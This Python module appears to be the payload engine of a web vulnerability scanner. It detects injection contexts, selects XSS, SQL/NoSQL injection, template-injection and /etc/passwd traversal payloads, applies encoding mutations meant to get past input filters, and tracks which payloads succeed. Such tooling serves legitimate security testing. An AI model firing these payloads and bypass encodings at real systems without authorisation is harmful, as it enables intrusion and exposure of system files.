"""Centralized payload engine (Phase 3) — context-aware selection + mutation.

Moves hunters off a single hard-coded payload onto curated, context-aware
collections with encoding/mutation variants. Pure stdlib; deterministic so it's
testable. Hunters opt in — this does not spray every payload at every param.

Core ideas:
  * payloads organized by vuln class AND injection context
  * context detection (where a reflected marker landed: html/attr/js/url/css)
  * encoding + mutation transforms for filter-bypass validation
  * effectiveness tracking hook (feeds the learning loop)
"""
from __future__ import annotations

import base64
import html
import re
import urllib.parse
from dataclasses import dataclass, field

MARKER = "0mn1tr1xPL"


# -- injection-context detection --------------------------------------------

def detect_context(body: str, marker: str = MARKER) -> list[str]:
    """Where did the marker land in the response? Returns contexts, most
    specific first. Drives which payloads make sense."""
    if not body or marker not in body:
        return []
    ctxs = []
    # crude but useful: inspect the chars around each occurrence
    for m in re.finditer(re.escape(marker), body):
        i = m.start()
        before = body[max(0, i - 80):i]
        after = body[m.end():m.end() + 40]
        if re.search(r"<script[^>]*>[^<]*$", before, re.I) or "</script" in after[:20].lower():
            ctxs.append("js")
        elif re.search(r"=\s*['\"][^'\"]*$", before):
            ctxs.append("attribute")
        elif re.search(r"<[^>]*$", before):
            ctxs.append("tag")
        elif re.search(r"(href|src|action)\s*=\s*['\"]?[^'\"> ]*$", before, re.I):
            ctxs.append("url")
        elif re.search(r"style\s*=|{[^}]*$", before):
            ctxs.append("css")
        else:
            ctxs.append("html")
    # dedupe, keep order
    seen, out = set(), []
    for c in ctxs:
        if c not in seen:
            seen.add(c); out.append(c)
    return out


# -- payload collections -----------------------------------------------------

@dataclass
class Payload:
    value: str
    context: str = "any"          # html | attribute | js | url | css | any
    note: str = ""


# XSS payloads keyed by context (benign: alert(document.domain)-style markers)
_XSS = {
    "html": [f"<x{MARKER}>", f"<img src=x onerror=alert('{MARKER}')>",
             f"<svg/onload=alert('{MARKER}')>"],
    "attribute": [f"\"><img src=x onerror=alert('{MARKER}')>",
                  f"' autofocus onfocus=alert('{MARKER}') x='"],
    "js": [f"';alert('{MARKER}');//", f"</script><svg onload=alert('{MARKER}')>"],
    "url": [f"javascript:alert('{MARKER}')"],
    "css": [f"</style><svg onload=alert('{MARKER}')>"],
}
_SQLI = ["'", "\"", "' OR '1'='1", "')--", "' AND SLEEP(5)--", "1) OR (1=1"]
_NOSQLI = ['{"$ne":null}', '{"$gt":""}', "[$ne]="]
_SSTI = ["{{7331*7}}", "${7331*7}", "#{7331*7}", "<%= 7331*7 %>", "${{7331*7}}"]
_LFI = ["../../../../etc/passwd", "....//....//etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd%00"]

_COLLECTIONS = {"xss": _XSS, "sqli": _SQLI, "nosqli": _NOSQLI,
                "ssti": _SSTI, "lfi": _LFI}


def payloads_for(vuln_class: str, context: str | None = None) -> list[str]:
    coll = _COLLECTIONS.get(vuln_class)
    if coll is None:
        return []
    if isinstance(coll, dict):
        if context and context in coll:
            return list(coll[context])
        # context unknown -> a compact cross-context set
        out = []
        for c in ("html", "attribute", "js"):
            out += coll.get(c, [])
        return out
    return list(coll)


# -- encoding / mutation transforms (filter-bypass validation) --------------

def mutate(payload: str) -> dict[str, str]:
    """Return a dict of {technique: transformed payload}. Used to validate input
    filters / canonicalization, never to evade monitoring."""
    return {
        "raw": payload,
        "url": urllib.parse.quote(payload),
        "double_url": urllib.parse.quote(urllib.parse.quote(payload)),
        "html_entity": html.escape(payload),
        "unicode_escape": payload.encode("unicode_escape").decode(),
        "case_swap": payload.swapcase(),
        "base64": base64.b64encode(payload.encode()).decode(),
    }


# -- effectiveness tracking (feeds learning) --------------------------------

@dataclass
class PayloadStats:
    tried: int = 0
    hit: int = 0

    def rate(self) -> float:
        return self.hit / self.tried if self.tried else 0.0


class PayloadEngine:
    def __init__(self):
        self._stats: dict[tuple, PayloadStats] = {}

    def select(self, vuln_class: str, response_body: str | None = None,
               marker: str = MARKER) -> list[str]:
        """Context-aware selection: if a prior reflection is given, choose the
        payloads for that context; else a compact default set."""
        ctx = None
        if response_body:
            ctxs = detect_context(response_body, marker)
            ctx = ctxs[0] if ctxs else None
        return payloads_for(vuln_class, ctx)

    def record(self, vuln_class: str, payload: str, hit: bool) -> None:
        key = (vuln_class, payload)
        st = self._stats.setdefault(key, PayloadStats())
        st.tried += 1
        if hit:
            st.hit += 1

    def best(self, vuln_class: str, k: int = 3) -> list[str]:
        items = [(p, s.rate()) for (vc, p), s in self._stats.items() if vc == vuln_class]
        items.sort(key=lambda t: -t[1])
        return [p for p, _ in items[:k]]
